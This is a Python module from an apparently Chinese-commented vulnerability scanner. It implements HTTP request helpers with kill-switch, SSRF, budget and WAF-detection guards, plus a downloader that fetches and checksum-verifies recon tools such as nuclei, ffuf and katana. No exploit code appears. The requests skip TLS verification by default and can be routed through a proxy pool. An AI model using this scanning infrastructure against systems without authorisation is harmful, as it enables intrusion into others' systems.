
    见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— `_http_request`
    把 `asyncio.TimeoutError` **吞成返回值** `(0, "[REQUEST-FAILED] Timeout after …s", {})`
    **从不抛异常** ⇒ 引擎里所有 `except asyncio.TimeoutError` 都是死分支，且真实超时时探针
    拿到的是 **status 0**（目标挂死时静默零发现）。需要判超时的引擎应改用本函数。

    判据（契约，留在本文件）：status 为 0/None 且文本含 `Timeout after`
    （`_http_request` 的固定编码）。
    """
    try:
        if isinstance(resp, (tuple, list)):
            status = resp[0] if len(resp) > 0 else None
            text = resp[1] if len(resp) > 1 else ""
        else:
            status = getattr(resp, "status", None)
            text = ""
    except Exception:  # noqa: BLE001 - Determination function must not throw
        return False
    try:
        return int(status or 0) == 0 and "Timeout after" in str(text)
    except (TypeError, ValueError):
        return False


async def _read_capped(resp: aiohttp.ClientResponse, limit: int) -> Tuple[bytes, bool]:
    """读满响应体（上限 limit 字节），返回 (原始字节, 是否截断)。

    见 docs/records/incidents/2026-09-15-stream-reader-short-read.md —— aiohttp 的
    ``StreamReader.read(n)`` **只要缓冲里有数据就返回**，并不保证读满 n 字节——旧写法
    ``read(MAX_RESPONSE_SIZE + 1)`` 因此把 1MB 响应静默截断成首个 chunk（实测 130915 字节），
    表现为：① 大页面证据/分析不完整；② 基线走完整文本、攻击响应被截断 ⇒ 长度差被误判为
    "响应长度异常变化"（误报）。这里改为循环读到 EOF 或达到上限，内存占用上限 = limit + 一个 chunk。
    """
    chunks: List[bytes] = []
    total = 0
    truncated = False
    while True:
        chunk = await resp.content.read(_READ_CHUNK)
        if not chunk:
            break
        chunks.append(chunk)
        total += len(chunk)
        if total >= limit:
            truncated = True
            break
    return b"".join(chunks), truncated


async def _read_response(resp: aiohttp.ClientResponse) -> Tuple[int, str, Dict]:
    content_length = resp.headers.get('Content-Length')
    if content_length:
        try:
            cl = int(content_length)
            if cl > MAX_RESPONSE_SIZE:
                raw, _ = await _read_capped(resp, MAX_RESPONSE_SIZE)
                text = raw.decode('utf-8', errors='ignore')
                text += "\n... [截断: 响应体过大]"
                return resp.status, text, _CIHeaders(resp.headers)
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt main process
            audit_suppressed()

    try:
        raw, truncated = await _read_capped(resp, MAX_RESPONSE_SIZE + 1)
        if truncated or len(raw) > MAX_RESPONSE_SIZE:
            raw = raw[:MAX_RESPONSE_SIZE]
            text = raw.decode('utf-8', errors='ignore')
            text += "\n... [截断]"
        else:
            text = raw.decode('utf-8', errors='ignore')
    except UnicodeDecodeError:
        text = raw.decode('latin-1', errors='ignore')
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt main process
        text = await resp.text(errors='ignore')

    # 2026-11-22 会话过期看门狗：HTTP 层唯一出口挂概率性检测（401/403/登录页特征）。
    # 检测失败绝不影响主流程；host 达阈值的事件由编排层消费（停新任务+报告标注）。
    try:
        from vulnclaw.core.session_watchdog import note_response
        note_response(str(resp.url), resp.status, text)
    except Exception:  # noqa: BLE001
        audit_suppressed()

    # 2026-12-06 WAF 哨兵（goal Round2）：同一出口挂中途 WAF 拦截观测（头指纹=强证据，
    # 正文措辞+403/429=弱证据）。per-host 滑动窗口，达阈值事件由编排层消费做降级。
    try:
        from vulnclaw.core.waf_sentinel import note_response as _waf_note
        _waf_ev = _waf_note(str(resp.url), resp.status, resp.headers, text)
        if _waf_ev:
            try:
                logger.warning(f"🛡️ [WAF哨兵] {_waf_ev['host']} 拦截证据达标（streak={_waf_ev.get('streak')}, ratio={_waf_ev.get('ratio')}）→ 后续任务降级")
            except Exception:  # noqa: BLE001
                audit_suppressed()
    except Exception:  # noqa: BLE001 - 哨兵故障不影响主流程
        audit_suppressed()

    return resp.status, text, _CIHeaders(resp.headers)


# ============================================================
# ============================================================
def _pool_active_proxy() -> Optional[str]:
    """P3-4: settings.proxy 为空时从代理池取最优可用代理（失败静默返回 None）。"""
    try:
        from vulnclaw.core.proxy_pool import get_active_proxy
        return get_active_proxy()
    except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        return None


async def async_get(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('GET', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_post(url: str, data=None, json=None, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    kwargs['data'] = data
    kwargs['json'] = json
    return await _http_request('POST', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_put(url: str, data=None, json=None, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    kwargs['data'] = data
    kwargs['json'] = json
    return await _http_request('PUT', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_delete(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('DELETE', url, session, headers, timeout, no_retry=no_retry, **kwargs)


async def async_options(url: str, session=None, headers=None, timeout=None, no_retry: bool = False, **kwargs) -> Tuple[int, str, Dict]:
    return await _http_request('OPTIONS', url, session, headers, timeout, no_retry=no_retry, **kwargs)


# ============================================================
# ============================================================
def sync_get(url: str, **kwargs) -> Tuple[int, str, Dict]:
    try:
        import requests
    except ImportError:
        return 0, "requests 未安装", {}

    kwargs.setdefault('timeout', settings.timeout)
    kwargs.setdefault('headers', {'User-Agent': settings.user_agent})
    kwargs.setdefault('verify', False)

    _proxy = settings.proxy or _pool_active_proxy()
    if _proxy:
        kwargs.setdefault('proxies', {'http': _proxy, 'https': _proxy})

    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    _budget_blocked = _request_budget_block_reason(url)
    if _budget_blocked:
        return 0, f"[REQUEST-BUDGET] {_budget_blocked}", {}

    _t0 = time.perf_counter()
    try:
        resp = requests.get(url, **kwargs)
        _result = (resp.status_code, resp.text, _CIHeaders(resp.headers))
    except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        # Prefix failure text with `[REQUEST-FAILED]`: Exception text is not a server response
        # The engine's error feature matching must identify it first (otherwise, a single client error will be treated as a "server error echo")
        _result = (0, f"[REQUEST-FAILED] {str(e)[:200]}", {})
    _archive_http_exchange(
        'GET', url, kwargs.get('headers'),
        kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
        _result, (time.perf_counter() - _t0) * 1000.0,
    )
    return _result


def sync_post(url: str, **kwargs) -> Tuple[int, str, Dict]:
    try:
        import requests
    except ImportError:
        return 0, "requests 未安装", {}

    kwargs.setdefault('timeout', settings.timeout)
    kwargs.setdefault('headers', {'User-Agent': settings.user_agent})
    kwargs.setdefault('verify', False)

    _proxy = settings.proxy or _pool_active_proxy()
    if _proxy:
        kwargs.setdefault('proxies', {'http': _proxy, 'https': _proxy})

    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    _budget_blocked = _request_budget_block_reason(url)
    if _budget_blocked:
        return 0, f"[REQUEST-BUDGET] {_budget_blocked}", {}

    _t0 = time.perf_counter()
    try:
        resp = requests.post(url, **kwargs)
        _result = (resp.status_code, resp.text, _CIHeaders(resp.headers))
    except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        _result = (0, f"[REQUEST-FAILED] {str(e)[:200]}", {})
    _archive_http_exchange(
        'POST', url, kwargs.get('headers'),
        kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
        _result, (time.perf_counter() - _t0) * 1000.0,
    )
    return _result


# ============================================================
# ============================================================
def run_sync(coro):
    """在同步上下文安全运行协程（P3-12，2026-09-15）。

    为什么需要：`asyncio.run()` 在"已有运行中事件循环"的线程里会直接抛
    RuntimeError（例如 async 上下文中被同步工具函数调用），是潜在崩溃点。
    本函数统一处理两种情况：
      · 当前线程无运行循环 → 直接 asyncio.run（等价原行为，绝大多数入口路径）；
      · 当前线程有运行循环 → 新线程 + 独立事件循环执行并等待结果。

    注意：协程若持有绑定当前 loop 的资源（如当前 loop 的 aiohttp session），
    不可跨线程复用 —— 此类调用点（引擎内 `resp.text()`）保持原生 asyncio.run
    并附注释说明，不在此 helper 覆盖范围。
    """
    import asyncio as _asyncio
    try:
        _asyncio.get_running_loop()
    except RuntimeError:
        return _asyncio.run(coro)
    import concurrent.futures
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(lambda: _asyncio.run(coro)).result()


def sync_resp_text(resp) -> str:
    """同步取响应文本（**不启动事件循环**；P3-12 收敛引擎内 asyncio.run）。

    背景：引擎的同步解析函数曾用 `asyncio.run(resp.text())` —— 在事件循环内
    调用会直接抛 RuntimeError；且 aiohttp response 绑定创建它的 loop，
    也不能换线程跑（run_sync 不适用）。规则：
      ① tuple（引擎惯用 (status, text, headers)）→ 取 text；
      ② aiohttp response 且 body 已读（_body 非 None）→ 直接解码；
      ③ 其余（body 未读/未知对象）→ 空串（宁可空串，绝不炸/阻塞）。
    """
    try:
        if isinstance(resp, tuple):
            return resp[1] if len(resp) > 1 and resp[1] else ""
        body = getattr(resp, "_body", None)
        if body is None:
            return ""
        if isinstance(body, bytes):
            return body.decode("utf-8", errors="replace")
        return str(body)
    except Exception:  # noqa: BLE001
        return ""


# ============================================================
# ============================================================
async def run_cmd_async(cmd: List[str], timeout: int = 120) -> Tuple[int, str, str]:
    if not isinstance(cmd, list):
        raise ValueError("cmd 必须为列表")
    if not cmd:
        raise ValueError("cmd 列表不能为空")

    logger.debug(f"执行命令: {' '.join(cmd)}")

    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        try:
            stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            return proc.returncode, stdout.decode(errors='ignore'), stderr.decode(errors='ignore')
        except asyncio.TimeoutError:
            proc.kill()
            await proc.wait()
            return -1, "", f"Timeout after {timeout}s"
        except asyncio.CancelledError:
            # Must be handled separately——`except Exception` does not catch CancelledError (Py3.8 onwards, inherits)
            await kill_subprocess_on_timeout(proc)
            raise
    except FileNotFoundError:
        return -1, "", f"FileNotFound: {cmd[0]}"
    except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
        return -1, "", str(e)


# ============================================================
# ============================================================
_TOOL_CACHE = {}
#: Note: `_TOOL_CACHE` must remain a plain dict —— `tests/test_tool_path_resolution.py`
_TOOL_CACHE_STAMP = None
_TOLD_MISSING = set()
THIRDPARTY_SETUP_HINT = "运行  python scan.py setup --download-thirdparty  自动下载补齐"


def tool_env_fingerprint():
    """工具「解析环境」的目录指纹：`thirdparty/` 与 venv `Scripts`/`bin` 的 mtime_ns。

    2026-10-14 平台化改造（扩展性）：此前 `_TOOL_CACHE` 是**永久缓存**，且
    **负结果（None）同样被永久记住** ⇒ 进程运行期间往 `thirdparty/` 拷入新工具后，
    `get_tool_path` / `tool_available` 仍返回 None，直到**重启进程**才可见。
    对「拷一个二进制 + 声明一条 YAML 即可扩展」的平台目标而言这是硬阻塞。

    只取这两个目录**自身**的 mtime（不递归、不遍历），代价是两次 `os.stat`，
    相对 `get_tool_path` 内部本就要做的 `shutil.which`（多次 stat + PATH 扫描）
    可忽略。**不做节流**：节流会引入时序不确定性，而本函数是纯观测，无副作用。

    目录不存在 → 记 0（保持确定性，不抛异常）。
    """
    stamps = []
    for d in (str(settings.thirdparty_dir), _interpreter_bin_dir() or ""):
        try:
            stamps.append(os.stat(d).st_mtime_ns)
        except OSError:
            stamps.append(0)
    return tuple(stamps)


# =====================================================================
# =====================================================================
THIRDPARTY_TOOLS = [
    {
        "name": "nuclei",
        # Version number must match the actual binary, otherwise --download-thirdparty will install the old version as the new one.
        "ver": "3.11.1",
        "owner": "projectdiscovery",
        "repo": "nuclei",
        "bin": {
            "win": "nuclei.exe",
            "linux": "nuclei",
            "darwin": "nuclei",
        },
        "post_update_templates": True,
    },
    {
        "name": "subfinder",
        "ver": "2.6.6",
        "owner": "projectdiscovery",
        "repo": "subfinder",
        "bin": {
            "win": "subfinder.exe",
            "linux": "subfinder",
            "darwin": "subfinder",
        },
    },
    {
        "name": "httpx",
        "ver": "1.6.9",
        "owner": "projectdiscovery",
        "repo": "httpx",
        "bin": {
            "win": "httpx.exe",
            "linux": "httpx",
            "darwin": "httpx",
        },
    },
    {
        "name": "interactsh-client",
        "ver": "1.1.10",
        "owner": "projectdiscovery",
        "repo": "interactsh",
        "bin": {
            "win": "interactsh-client.exe",
            "linux": "interactsh-client",
            "darwin": "interactsh-client",
        },
    },
    {
        "name": "ffuf",
        "ver": "2.1.0",
        "owner": "ffuf",
        "repo": "ffuf",
        "bin": {
            "win": "ffuf.exe",
            "linux": "ffuf",
            "darwin": "ffuf",
        },
    },
    {
        "name": "trivy",
        # Only returns download URL for archive/refs/tags/*, but it's always 404 (3 rounds × 3 mirrors all failed).
        "ver": "0.74.0",
        "owner": "aquasecurity",
        "repo": "trivy",
        "bin": {
            "win": "trivy.exe",
            "linux": "trivy",
            "darwin": "trivy",
        },
    },
    # -------- Spider/History Data Tool (Plan ②: Complete real scanning for missing items; download failure will automatically downgrade without blocking) --------
    {
        "name": "gau",
        "ver": "2.0.9",
        "owner": "lc",
        "repo": "gau",
        "bin": {
            "win": "gau.exe",
            "linux": "gau",
            "darwin": "gau",
        },
    },
    {
        "name": "katana",
        "ver": "1.1.3",
        "owner": "projectdiscovery",
        "repo": "katana",
        "bin": {
            "win": "katana.exe",
            "linux": "katana",
            "darwin": "katana",
        },
    },
    # It's just that the binary has never been downloaded (_check_tool returns False, so it silently skips without error ⇒ the issue is not visible for a long time).
    {
        "name": "cdncheck",
        "ver": "1.3.1",
        "owner": "projectdiscovery",
        "repo": "cdncheck",
        "bin": {
            "win": "cdncheck.exe",
            "linux": "cdncheck",
            "darwin": "cdncheck",
        },
    },
    {
        "name": "unfurl",
        "ver": "0.4.3",
        "owner": "tomnomnom",
        "repo": "unfurl",
        "bin": {
            "win": "unfurl.exe",
            "linux": "unfurl",
            "darwin": "unfurl",
        },
    },
    {
        "name": "anew",
        "ver": "0.1.1",
        "owner": "tomnomnom",
        "repo": "anew",
        "bin": {
            "win": "anew.exe",
            "linux": "anew",
            "darwin": "anew",
        },
    },
]


def _tp_os_key() -> str:
    if os.name == "nt":
        return "win"
    if sys.platform == "darwin":
        return "darwin"
    return "linux"


def _tp_arch_suffix() -> str:
    """返回 Release 文件名里常见的 arch 后缀段（不含平台）"""
    import struct
    bits = struct.calcsize("P") * 8
    machine = (os.environ.get("PROCESSOR_ARCHITECTURE") or platform.machine() or "").lower()
    if bits == 32 or machine in ("x86", "i386", "386"):
        return "386"
    if "arm" in machine or "aarch" in machine:
        return "arm64"
    return "amd64"


_TP_UA = "VULNCLAW-setup/0.2"
# This process's dead download source (connection-level failure flag, to avoid repeated collisions of subsequent tools in the same batch).
_TP_DEAD_CANDIDATES: set = set()


def _tp_mirrors() -> list:
    """镜像前缀列表（TOOL_DOWNLOAD_MIRRORS，逗号分隔；镜像 URL=前缀+原始完整 GitHub URL）。"""
    from vulnclaw.config.settings import settings as _st
    raw = str(getattr(_st, "tool_download_mirrors", "") or "")
    return [m.strip().rstrip("/") for m in raw.split(",") if m.strip()]


def _tp_candidate_urls(url: str) -> list:
    """候选下载源：直连在前，镜像按配置顺序追加。"""
    urls = [url]
    for m in _tp_mirrors():
        cand = m + "/" + url
        if cand not in urls:
            urls.append(cand)
    return urls


def _tp_is_connect_error(e: Exception) -> bool:
    """连接级失败（超时/重置/拒连/DNS）判定——这类失败按"源"标记跳过；HTTP 4xx/5xx 是 URL 级问题不标记。"""
    import urllib.error as _uerr
    if isinstance(e, _uerr.HTTPError):
        return False
    if isinstance(e, (TimeoutError, ConnectionError, socket.timeout)):
        return True
    reason = getattr(e, "reason", None)
    if isinstance(reason, (TimeoutError, ConnectionError, OSError)):
        return True
    text = str(e).lower()
    return any(k in text for k in (
        "timed out", "timeout", "connection reset", "connection refused",
        "unreachable", "getaddrinfo failed", "temporary failure",
        "10054", "10060", "10013",
    ))


def _tp_fetch_text(url: str, timeout: int = 30) -> Optional[str]:
    """拉取小文本（checksums 等）：走候选源（直连+镜像），全部失败返回 None（软失败）。"""
    import urllib.request
    for cand in _tp_candidate_urls(url):
        try:
            req = urllib.request.Request(cand, headers={"User-Agent": _TP_UA})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.read().decode("utf-8", errors="replace")
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            continue
    return None


_TP_CHECKSUM_OWNERS = {"projectdiscovery", "ffuf"}


def _tp_checksum_url(tool: dict) -> Optional[str]:
    owner = tool.get("owner", "")
    if owner not in _TP_CHECKSUM_OWNERS:
        return None
    repo, ver = tool["repo"], tool["ver"]
    return (
        f"https://github.com/{owner}/{repo}/releases/download/"
        f"v{ver}/{repo}_{ver}_checksums.txt"
    )


def _tp_verify_archive_checksum(archive: Path, tool: dict, asset_name: str) -> str:
    """官方 checksums 硬校验。

    返回 ""（校验通过）或软告警文案（官方无 checksums/拉取失败/无条目 → 放行并提示）；
    哈希不匹配 → raise ValueError（硬拒装，防投毒/损坏）。
    """
    csum_url = _tp_checksum_url(tool)
    if not csum_url:
        return "该工具官方未发布 checksums，改用本地 manifest 比对"
    text = _tp_fetch_text(csum_url)
    if not text:
        return "官方 checksums 拉取失败，跳过本轮硬校验（仍记入本地 manifest 比对）"
    want = None
    aname = (asset_name or archive.name).lower()
    for line in text.splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[1].lstrip("*").lower() == aname:
            want = parts[0].lower()
            break
    if not want:
        return f"官方 checksums 中无 {aname} 条目，跳过硬校验"
    import hashlib
    h = hashlib.sha256()
    with open(archive, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    got = h.hexdigest()
    if got != want:
        raise ValueError(
            f"SHA256 与官方不符，已拒装（可能被篡改/损坏）：官方 {want[:16]}… / 实际 {got[:16]}…"
        )
    return ""


def _tp_api_assets(owner: str, repo: str, ver: str) -> list:
    """GitHub API 拉取 release assets（仅直连 api.github.com，尽力而为）。"""
    import urllib.request
    api = f"https://api.github.com/repos/{owner}/{repo}/releases/tags/v{ver}"
    req = urllib.request.Request(
        api, headers={"User-Agent": _TP_UA, "Accept": "application/vnd.github+json"}
    )
    with urllib.request.urlopen(req, timeout=settings.http_connect_timeout) as resp:
        return (json.loads(resp.read().decode("utf-8")) or {}).get("assets", []) or []


def _tp_api_asset_url(tool: dict) -> Optional[str]:
    """固定 URL 失败的兜底：按当前平台提示词从 API assets 里挑匹配资产（防上游改 Release 命名结构）。"""
    try:
        assets = _tp_api_assets(tool["owner"], tool["repo"], tool["ver"])
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
        return None
    os_key = _tp_os_key()
    arch = _tp_arch_suffix()
    os_hints = {"win": ("windows",), "linux": ("linux",),
                "darwin": ("macos", "darwin", "mac")}[os_key]
    arch_hints = {"amd64": ("amd64", "x86_64", "64bit"), "arm64": ("arm64", "aarch64"),
                  "386": ("386", "i386")}[arch]
    best, best_score = None, -1
    for a in assets:
        n = str(a.get("name") or "").lower()
        if not n.endswith((".zip", ".tar.gz", ".tgz")):
            continue
        if "checksums" in n or ".sbom" in n or n.endswith(".json"):
            continue
        if not any(h in n for h in os_hints):
            continue
        if not any(h in n for h in arch_hints):
            continue
        score = sum(1 for h in os_hints if h in n) + sum(1 for h in arch_hints if h in n)
        if score > best_score:
            best, best_score = a.get("browser_download_url"), score
    return best


def _tp_release_url(tool: dict) -> tuple[str, str]:
    """返回 (download_url, archive_ext)。ext 不带点，如 'zip' / 'tar.gz'。"""
    owner = tool["owner"]
    repo = tool["repo"]
    ver = tool["ver"]
    os_key = _tp_os_key()
    arch = _tp_arch_suffix()

    if owner == "projectdiscovery":
        os_name = {"win": "windows", "linux": "linux", "darwin": "macOS"}[os_key]
        ext = "zip" if os_key == "win" else "zip"
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
        )
        return url, ext

    # -------- ffuf --------
    if owner == "ffuf":
        os_name = {"win": "windows", "linux": "linux", "darwin": "darwin"}[os_key]
        ext = "zip" if os_key in ("win", "darwin") else "tar.gz"
        if os_key == "darwin":
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_{os_name}_{arch}.zip"
            )
        else:
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
            )
        return url, ext


    if owner == "tomnomnom":
        #   anew        0.1.1 → .zip
        _ext = "zip" if repo in ("unfurl", "anew") else "tgz"
        os_name = {"win": "windows", "linux": "linux", "darwin": "darwin"}[os_key]
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}-{os_name}-{arch}-{ver}.{_ext}"
        )
        return url, ("zip" if _ext == "zip" else "tar.gz")

    # -------- trivy --------
    if owner == "aquasecurity":
        if os_key == "win":
            bits_suffix = "64bit" if arch == "amd64" else arch
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_windows-{bits_suffix}.zip"
            )
            return url, "zip"
        if os_key == "darwin":
            mac_arch = "ARM64" if arch == "arm64" else "64bit"
            url = (
                f"https://github.com/{owner}/{repo}/releases/download/"
                f"v{ver}/{repo}_{ver}_macOS-{mac_arch}.tar.gz"
            )
            return url, "tar.gz"
        bits_suffix = "64bit" if arch == "amd64" else arch
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_Linux-{bits_suffix}.tar.gz"
        )
        return url, "tar.gz"

    # -------- lc/gau --------
    if owner == "lc":
        os_name = {"win": "windows", "linux": "linux", "darwin": "macOS"}[os_key]
        ext = "zip" if os_key == "win" else "tar.gz"
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_{ver}_{os_name}_{arch}.{ext}"
        )
        return url, ext

    # -------- jaeles-project/gospider --------
    if owner == "jaeles-project":
        os_name = "windows" if os_key == "win" else ("linux" if os_key == "linux" else "macos")
        arch_name = ("x86_64" if arch == "amd64" else arch)
        ext = "zip"
        url = (
            f"https://github.com/{owner}/{repo}/releases/download/"
            f"v{ver}/{repo}_v{ver}_{os_name}_{arch_name}.{ext}"
        )
        return url, ext

    raise ValueError(f"未实现 {tool['name']} 的下载 URL 规则")


def _tp_progress(rep: str, downloaded: int, total: int | None) -> None:
    if total:
        pct = downloaded * 100 // total
        bar = "#" * (pct // 4) + "-" * (25 - pct // 4)
        mb = f"{downloaded / 1024 / 1024:5.1f}MB / {total / 1024 / 1024:5.1f}MB"
        sys.stdout.write(f"\r  [{bar}] {pct:3d}%  {mb}  {rep}")
    else:
        mb = f"{downloaded / 1024 / 1024:5.1f}MB"
        sys.stdout.write(f"\r  {mb}  {rep}")
    sys.stdout.flush()


def _tp_fetch(url: str, dest: Path, timeout: int) -> None:
    """单次下载尝试（成功写满 dest；失败可能留下半截文件，由调用方清理）。"""
    import urllib.request
    # Add User-Agent, otherwise some GitHub asset CDN will return 403
    req = urllib.request.Request(url, headers={"User-Agent": _TP_UA})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        total = resp.headers.get("Content-Length")
        total_i = int(total) if total and total.isdigit() else None
        done = 0
        chunk = 64 * 1024
        with open(dest, "wb") as f:
            while True:
                buf = resp.read(chunk)
                if not buf:
                    break
                f.write(buf)
                done += len(buf)
                _tp_progress(url.rsplit("/", 1)[-1][:28], done, total_i)
    sys.stdout.write("\n")
    sys.stdout.flush()


def _tp_download(url: str, dest: Path, tool_label: str, timeout: int = 60) -> str:
    """多候选（直连+镜像）+ 有限轮退避重试的下载入口。

    - 每轮遍历全部候选源，连接级失败的源本进程内标死（后续工具不再撞墙）；
    - 每次失败清理半截文件；
    - 返回实际下载成功的 URL；全部失败 raise RuntimeError。
    """
    from vulnclaw.config.settings import settings as _st
    import time as _time
    attempts = max(1, int(getattr(_st, "tool_download_retries", 3) or 3))
    total_cands = len(_tp_candidate_urls(url))
    last_err: Exception | None = None
    for attempt in range(attempts):
        cands = [c for c in _tp_candidate_urls(url) if c not in _TP_DEAD_CANDIDATES]
        if not cands:
            break
        for cand in cands:
            try:
                _tp_fetch(cand, dest, timeout)
                return cand
            except Exception as e:  # noqa: BLE001
                last_err = e
                if _tp_is_connect_error(e):
                    _TP_DEAD_CANDIDATES.add(cand)
                try:
                    dest.unlink()
                except OSError:
                    pass
                sys.stdout.write("\n")
                sys.stdout.flush()
        if attempt < attempts - 1:
            _time.sleep(0.5 * (attempt + 1))
    raise RuntimeError(
        f"{tool_label}: {attempts} 轮 × {total_cands} 个下载源全部失败: {last_err}"
    )


def _tp_extract(archive: Path, dest_dir: Path, bin_src_name: str, bin_dest: Path) -> None:
    """从压缩包里只挑出可执行文件 -> bin_dest。"""
    name = archive.name.lower()
    import tarfile
    import zipfile

    matched: Path | None = None
    if name.endswith(".zip"):
        with zipfile.ZipFile(archive, "r") as zf:
            for info in zf.infolist():
                leaf = os.path.basename(info.filename.replace("\\", "/"))
                if leaf == bin_src_name:
                    with zf.open(info) as src, open(bin_dest, "wb") as dst:
                        shutil.copyfileobj(src, dst)
                    matched = bin_dest
                    break
    else:
        # tar.gz / .tgz
        mode = "r:gz"
        with tarfile.open(archive, mode) as tf:
            for member in tf.getmembers():
                leaf = os.path.basename(member.name.replace("\\", "/"))
                if leaf == bin_src_name and member.isfile():
                    src_obj = tf.extractfile(member)
                    if src_obj is None:
                        continue
                    with open(bin_dest, "wb") as dst:
                        shutil.copyfileobj(src_obj, dst)
                    matched = bin_dest
                    break

    if matched is None:
        raise FileNotFoundError(
            f"压缩包里没找到 {bin_src_name}，请检查该版本 Release 结构是否变化: {archive}"
        )
    try:
        if os.name != "nt":
            os.chmod(bin_dest, 0o755)
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
        audit_suppressed()




def _sha256_file(path: Path) -> str:
    import hashlib
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _load_tool_manifest(third_dir: Path) -> dict:
    mf = third_dir / "tool_manifest.json"
    if not mf.exists():
        return {}
    try:
        import json as _json
        return _json.loads(mf.read_text(encoding="utf-8"))
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
        return {}


def _record_tool_manifest(third_dir: Path, name: str, ver: str, dest_file: Path) -> None:
    """记录已装工具 SHA256 到 manifest；同版本 hash 变化时告警（防替换/防损坏）。"""
    import json as _json
    try:
        cur = _sha256_file(dest_file)
    except OSError:
        return
    mf = third_dir / "tool_manifest.json"
    data = _load_tool_manifest(third_dir)
    prev = data.get(name)
    if prev and prev.get("ver") == ver and prev.get("sha256") and prev["sha256"] != cur:
        logger.warning(
            f"⚠️ [工具校验] {name} v{ver} 与上次安装的 SHA256 不一致（文件可能被替换/损坏）；"
            f"上次 {prev['sha256'][:16]}… / 本次 {cur[:16]}…"
        )
    data[name] = {"ver": ver, "sha256": cur}
    try:
        mf.write_text(_json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
    except OSError:
        audit_suppressed()




def plan_tool_install() -> list:
    """工具体检（只检查不下载）：返回 thirdparty/ 下缺失的工具清单。

    判定缺失：目标二进制不存在，或存在但 < 100KB（残留/损坏文件）。
    """
    from vulnclaw.config.settings import settings as _st

    third_dir = Path(_st.thirdparty_dir)
    os_key = _tp_os_key()
    missing = []
    for tool in THIRDPARTY_TOOLS:
        bin_name = tool["bin"][os_key]
        dest = third_dir / bin_name
        if not dest.exists() or dest.stat().st_size < 100 * 1024:
            missing.append(tool)
    return missing


def _github_reachable(timeout: int = 5) -> bool:
    """快速连通性预检：GitHub 不通时跳过自动安装（避免每次扫描空等超时）。"""
    import urllib.request
    try:
        req = urllib.request.Request(
            "https://github.com", method="HEAD",
            headers={"User-Agent": "VULNCLAW-tool-health/0.1"},
        )
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status < 500
    except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
        return False


def _mirror_reachable(timeout: int = 3) -> bool:
    """镜像前缀连通性预检：GitHub 直连不可达但镜像可用时，仍尝试自动安装（经镜像下载）。"""
    mirrors = _tp_mirrors()
    if not mirrors:
        return False
    import urllib.request
    for m in mirrors[:3]:
        try:
            req = urllib.request.Request(m, method="HEAD", headers={"User-Agent": _TP_UA})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                if resp.status < 500:
                    return True
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            continue
    return False


def ensure_thirdparty_tools(auto_install: bool | None = None) -> tuple:
    """扫描/启动前的工具体检入口。

    语义（尽力而为）：
      - 无缺失 → (0, 0)，零开销返回
      - 有缺失且 auto_install（默认取 settings.tool_auto_install）→ 尝试自动下载；
        GitHub 不可达 / 下载失败 → 打警告继续，绝不阻塞扫描
